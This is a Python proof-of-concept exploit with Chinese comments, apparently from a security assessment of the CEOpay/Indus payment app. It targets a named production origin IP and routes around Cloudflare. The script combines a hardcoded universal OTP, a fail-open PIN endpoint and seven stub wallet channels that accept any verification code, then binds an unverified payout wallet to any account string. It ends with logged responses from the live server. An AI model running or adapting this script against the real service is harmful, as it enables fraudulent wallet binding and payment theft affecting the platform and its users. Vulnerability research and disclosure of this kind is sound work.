#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CEOpay/Indus /app/wallet/bind-verify 桩通道 OTP 零校验 -> 零验证绑定收款钱包
finding_id=3792 / task#237 / 2026-11-13 08:31-08:52 UTC / 生产源站 35.154.115.247

原理
----
/app/wallet/bind-verify 按 channelId 分派到不同通道实现。其中 7 个 channelId
(10/14/15/16/17/18/20) 是桩实现：
  * 完全不读取 verifyCode —— 缺参 / 空串 / "000000" / "424242" / 非数字 全部 verified=true
  * 从未对该 account 调用过 /app/wallet/send-code
  * 直接返回 upis = [account + "@" + 固定后缀]（纯字符串拼接，无任何银行核验）
真实通道路由（13 AIRTEL / 19 NAVI / 21 PAYTM_PERSONAL / 22 PHONEPE_PERSONAL）
会真实校验 OTP 并拒绝 —— 这是本条成立的必要阴性对照。

随后 /app/wallet/bind 直接接受该 bind-verify 结果，创建 loginStatus=1 /
workStatus=1 的"已上线可接单收款"钱包，整段短信归属校验被跳过。

注：桩通道不出现在 GET /app/wallet/tools 返回的通道清单里（该接口只列真实通道
11/12/13/19/21/22），只能靠 channelId 全量枚举发现。

前置（均为既有漏洞，不是本条新发现）
------------------------------------
1. 一个 APP_USER 会话。零成本路径：POST /app/auth/register 带
   inviteCode=CEO2026 + code=131415（硬编码万能 OTP，见 kb 29014 / 28982）
2. 已首设支付 PIN：POST /app/user/pin，smsCode 只判非空（fail-open，见 kb 29014）

用法
----
  python3 poc.py --base http://<ORIGIN_IP> --host web.<domain> \
      --phone <自造号> --username <随机> --password '<REDACTED>' --pin <自有PIN>
      # 只读：通道枚举 + OTP 变体矩阵 + 阴性对照 + UPI 拼接证明
  python3 poc.py ... --do-bind
      # 追加写操作：真实创建一个钱包记录并复核 wallet/list

注意
----
  * 必须 --noproxy '*' 直连源站并显式带 Host，绕过 Cloudflare 与平台 mitm 代理；
    走代理会得到 502/000/TLS EOF 或被改写 = 假阴性。
  * 只用自己注册的测试账号与自造 account 字符串，不要填真实他人手机号/UPI。
  * --do-bind 会在目标侧真实落库，先在授权范围内确认。
"""

import argparse
import json
import sys
import time

try:
    import requests
except ImportError:
    sys.exit("pip install requests")

# 本轮实测观察到的后缀映射，仅作判读参考（实现可能变）
OBSERVED_STUB = {
    10: "paytm",
    14: "phonepe",
    15: "induspay",
    16: "freo",
    17: "jiofinance",
    18: "utkarsh",
    20: "bharatpe",
}
# 已知真实校验 OTP 的通道，用于阴性对照
REAL_CONTROL = [13, 19, 21, 22]


def jd(resp):
    try:
        return resp.json()
    except Exception:
        return {}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="http://<ORIGIN_IP>")
    ap.add_argument("--host", default=None, help="直连源站时的 Host 头，如 web.<domain>")
    ap.add_argument("--phone", required=True, help="自造测试手机号（纯数字）")
    ap.add_argument("--username", default=None)
    ap.add_argument("--password", default=None)
    ap.add_argument("--invite", default="CEO2026")
    ap.add_argument("--otp", default="131415", help="该系硬编码万能码")
    ap.add_argument("--pin", default="136619", help="首设的自有支付 PIN")
    ap.add_argument("--scan-max", type=int, default=30, help="channelId 枚举上界")
    ap.add_argument("--do-bind", action="store_true", help="追加写操作：真建钱包")
    a = ap.parse_args()

    s = requests.Session()
    s.trust_env = False          # 关键：不吃 http_proxy / https_proxy
    base = a.base.rstrip("/")
    H = {"Content-Type": "application/json", "User-Agent": "okhttp/4.9.0"}
    if a.host:
        H["Host"] = a.host

    # ---------- 0. 取会话：先注册，已注册则回落到 sms/login ----------
    tok = None
    if a.username and a.password:
        body = {"phone": a.phone, "username": a.username, "password": a.password,
                "inviteCode": a.invite, "code": a.otp}
        r = s.post(base + "/app/auth/register", headers=H, json=body, timeout=20)
        tok = (jd(r).get("data") or {}).get("accessToken")
        print(f"[register] {r.status_code}/{len(r.content)}B token={'yes' if tok else 'no'}")
    if not tok:
        r = s.post(base + "/app/auth/sms/login", headers=H,
                   json={"phone": a.phone, "code": a.otp}, timeout=20)
        tok = (jd(r).get("data") or {}).get("accessToken")
        print(f"[sms/login] {r.status_code}/{len(r.content)}B token={'yes' if tok else 'no'}")
    if not tok:
        sys.exit("[!] 拿不到 accessToken：号码未注册 / 万能码已封 / 后端 502")
    A = dict(H, Authorization="Bearer " + tok)

    # ---------- 1. 首设支付 PIN（smsCode 只判非空；已设过则接口可能报错，忽略） ----------
    r = s.post(base + "/app/user/pin", headers=A,
               json={"newPin": a.pin, "smsCode": "abcdef"}, timeout=20)
    print(f"[pin] {r.status_code}/{len(r.content)}B {r.text[:120]}")

    # ---------- 2. 枚举 channelId：不带 verifyCode，看谁 verified=true ----------
    stub, notfound, gated = [], [], []
    for cid in range(0, a.scan_max + 1):
        r = s.post(base + "/app/wallet/bind-verify", headers=A,
                   json={"channelId": cid, "account": a.phone, "pin": a.pin}, timeout=20)
        j = jd(r)
        d = j.get("data") or {}
        if d.get("verified") is True:
            stub.append(cid)
            print(f"[ch={cid:>2}] VERIFIED  upis={d.get('upis')}")
        elif j.get("code") == 404:
            notfound.append(cid)
        elif j.get("code") == 400:
            gated.append(cid)
            print(f"[ch={cid:>2}] 400        {str(j.get('message', ''))[:90]}")
        time.sleep(0.4)
    print(f"\n[*] 桩通道(verified=true): {stub}")
    print(f"[*] 未配置(404 Tool not found): {notfound}")
    print(f"[*] 有校验或下游失败(400): {gated}")
    if not stub:
        print("[!] 没有通道放行：桩实现可能已修复或通道号已变")

    # ---------- 3. OTP 变体矩阵：证明 verifyCode 被完全忽略 ----------
    for cid in stub:
        for label, extra in (("缺参", {}), ("空串", {"verifyCode": ""}),
                             ("000000", {"verifyCode": "000000"}),
                             ("424242", {"verifyCode": "424242"}),
                             ("非数字", {"verifyCode": "abcdef"})):
            body = {"channelId": cid, "account": a.phone, "pin": a.pin}
            body.update(extra)
            r = s.post(base + "/app/wallet/bind-verify", headers=A, json=body, timeout=20)
            d = jd(r).get("data") or {}
            print(f"[ch={cid} verifyCode={label:<6}] {r.status_code}/{len(r.content)}B "
                  f"verified={d.get('verified')} upis={d.get('upis')}")
            time.sleep(0.4)

    # ---------- 4. 阴性对照：真实通道必须拒绝 ----------
    for cid in REAL_CONTROL:
        r = s.post(base + "/app/wallet/bind-verify", headers=A,
                   json={"channelId": cid, "account": a.phone,
                         "verifyCode": "000000", "pin": a.pin}, timeout=20)
        print(f"[control ch={cid}] {r.status_code}/{len(r.content)}B {r.text[:130]}")
        time.sleep(0.4)

    # ---------- 5. 机理证明：upiId 是 account 字符串机械拼接 ----------
    probe_cid = (stub or [10])[0]
    for fake in ("abc", "zz123456@evil", a.phone + " ", "0000000000"):
        r = s.post(base + "/app/wallet/bind-verify", headers=A,
                   json={"channelId": probe_cid, "account": fake, "pin": a.pin}, timeout=20)
        d = jd(r).get("data") or {}
        print(f"[forge account={fake!r}] upis={d.get('upis')}")
        time.sleep(0.4)

    # ---------- 6. 落地：bind 接受无 OTP 的 bind-verify 结果（写操作，需 --do-bind） ----------
    if a.do_bind and stub:
        cid = stub[0]
        suffix = OBSERVED_STUB.get(cid)
        body = {"channelId": cid, "account": a.phone,
                "verifyCode": "000000", "pin": a.pin}
        if suffix:
            body["upiId"] = f"{a.phone}@{suffix}"
        r = s.post(base + "/app/wallet/bind", headers=A, json=body, timeout=20)
        print(f"[bind ch={cid}] {r.status_code}/{len(r.content)}B {r.text[:300]}")
        d = jd(r).get("data") or {}
        ok = d.get("loginStatus") == 1 and d.get("workStatus") == 1
        print(f"[bind] loginStatus={d.get('loginStatus')} workStatus={d.get('workStatus')} -> "
              f"{'在线可接单收款（缺陷落地）' if ok else '未置位，检查 pin / 通道'}")
        r = s.get(base + "/app/wallet/list", headers=A, timeout=20)
        print(f"[wallet/list] {r.status_code}/{len(r.content)}B {r.text[:400]}")
    else:
        print("[*] 未加 --do-bind，跳过写操作（bind / wallet-list）")
    return 0


if __name__ == "__main__":
    sys.exit(main())


# ============================================================================
# 附：原始回显留存（2026-11-13 08:31-08:52 UTC，生产源站，全部 curl --noproxy '*'）
# ============================================================================
#
# 【0 会话】
# POST /app/auth/register
#   {"phone":"<PHONE>","username":"<USER>","password":"<REDACTED>",
#    "inviteCode":"CEO2026","code":"131415"}
#   -> 200 / 916B  {"code":200,"message":"success","data":{"accessToken":"eyJ...","refreshToken":"..."}}
#      userId=8098
#
# 【1 PIN 首设（fail-open，见 kb 29014）】
# POST /app/user/pin   {"newPin":"<PIN>","smsCode":"abcdef"}
#   -> 200 / 70B  {"code":200,"message":"success","data":null}
#
# 【2 决定性：channelId=10 完全不校验 OTP，且 UPI 由 account 拼接】
# POST /app/wallet/bind-verify
#   {"channelId":10,"account":"<ACCOUNT>","pin":"<PIN>"}          # 完全不提供 verifyCode
#   -> 200 / 168B
#      {"code":200,"message":"success","data":{"verified":true,"channelId":10,
#       "account":"<ACCOUNT>","upis":["<ACCOUNT>@paytm"],"upiPending":false}}
#
#   同通道变体矩阵（全部逐字节同形 200/success/verified=true）：
#     verifyCode 缺省 / "" / "000000" / "424242" / 非数字
#
# 【3 缺陷不是单通道特例：7 个 channelId 各自固定后缀】
#   ch=10 -> "<ACCOUNT>@paytm"      ch=14 -> "<ACCOUNT>@phonepe"
#   ch=15 -> "<ACCOUNT>@induspay"   ch=16 -> "<ACCOUNT>@freo"
#   ch=17 -> "<ACCOUNT>@jiofinance" ch=18 -> "<ACCOUNT>@utkarsh"
#   ch=20 -> "<ACCOUNT>@bharatpe"
#   全部 verified=true，且从未为该 account 调用过 /app/wallet/send-code
#
# 【4 阴性对照：真通道确实校验 OTP（缺这条就无法排除"所有通道都放行"）】
# POST /app/wallet/bind-verify {"channelId":13,"account":"<PHONE>","verifyCode":"000000","pin":"<PIN>"}
#   -> 200 / 184B {"code":400,"message":"Invalid verification code:
#        {\"errorCode\":-304,\"errorMsg\":\"OTP is incorrect or expired; try again.\"}"}
#   ch=19 -> 400 Invalid verification code: bank risk control 401
#   ch=21 -> 400 SESSION_INVALID / BE1423001
#   ch=22 -> 400 Invalid verification code: instance_id not found in DB, call /init_otp first
#   ch=11/12 -> 400，但报的是银行侧 UPI 未开通（说明 OTP 门已过，是下游失败）
#   ch=0/1/2/3/5/7/9/23..30 -> 200 / 77B {"code":404,"message":"Tool not found"}
#
# 【5 UPI ID 纯字符串拼接，无银行核验】
#   account="abc"          -> upis ["abc@paytm"]
#   account="zz136619@evil"-> upis ["zz136619@evil@paytm"]      # 畸形值原样拼入
#   account="<PHONE> "     -> upis ["<PHONE> @paytm"]           # 尾随空格保留
#   account="0000000000"   -> upis ["0000000000@paytm"]
#
# 【6 落地：bind 接受无 OTP 的 bind-verify 结果】
# POST /app/wallet/bind
#   {"channelId":10,"account":"<ACCOUNT>","upiId":"<ACCOUNT>@paytm",
#    "verifyCode":"000000","pin":"<PIN>"}
#   -> 200 / 239B {"code":200,"message":"success","data":{
#        "uuid":"<UUID>","channelId":10,"channelName":"Paytm Business",
#        "account":"<ACCOUNT>","upiId":"<ACCOUNT>@paytm",
#        "loginStatus":1,"workStatus":1}}
# GET /app/wallet/list
#   -> 200，数组含 {"id":1913,"uuid":"<UUID>","channelName":"Paytm Business",
#        "upiId":"<ACCOUNT>@paytm","workStatus":1,"loginStatus":1,"balance":6600,
#        "minReceiveAmount":10000,"maxReceiveAmount":5000000}
#
# 【7 影响边界：为什么定 high 而不是 critical】
#   · 前置成本为零（注册即得会话 + PIN fail-open），跳过的是"该银行账户/手机号归本人所有"
#     的唯一控制 —— 任何 APP_USER 可把任意 account 声明为自己的收款钱包。
#   · 未升 critical 的依据：本轮未发起或拦截任何真实资金（钱包余额 6600 为注册赠金）；
#     桩通道的余额/限额字段为模板值，未验证能否真正收到资金；用该 walletId 去 claim 代付单
#     返回 Order not found，未进入钱包校验阶段，故下游是否采信该桩钱包未闭环。
#
# 【8 证伪条件（均已实测排除）】
#   ① 缺参返 400 missing params  -> 实测仍 200 success，排除。
#   ② 7 通道返 404 Tool not found -> 实测返完整 verified/upis 业务对象，排除。
#   ③ /app/wallet/bind 拒绝该结果 -> 实测 200 且 wallet/list 出现 loginStatus=1 记录，排除。
#   ④ upis 来自银行真实查询      -> 实测 upiId ≡ account+"@"+固定后缀（含空格与 @evil），排除。
#
# 【9 未覆盖 / 交后续】
#   · ch=22 文案点名的 /init_otp（PhonePe 通道）未实测，可能是另一条真实 OTP 旁路入口。
#   · /app/wallet/bind-upis（前端 reloginRefreshUpis / retryBindUpis 使用，参数同 send-code）
#     未测，可能对桩通道同样放行。
#   · 桩钱包能否真正接单收款（payout tasks claim 侧）未闭环。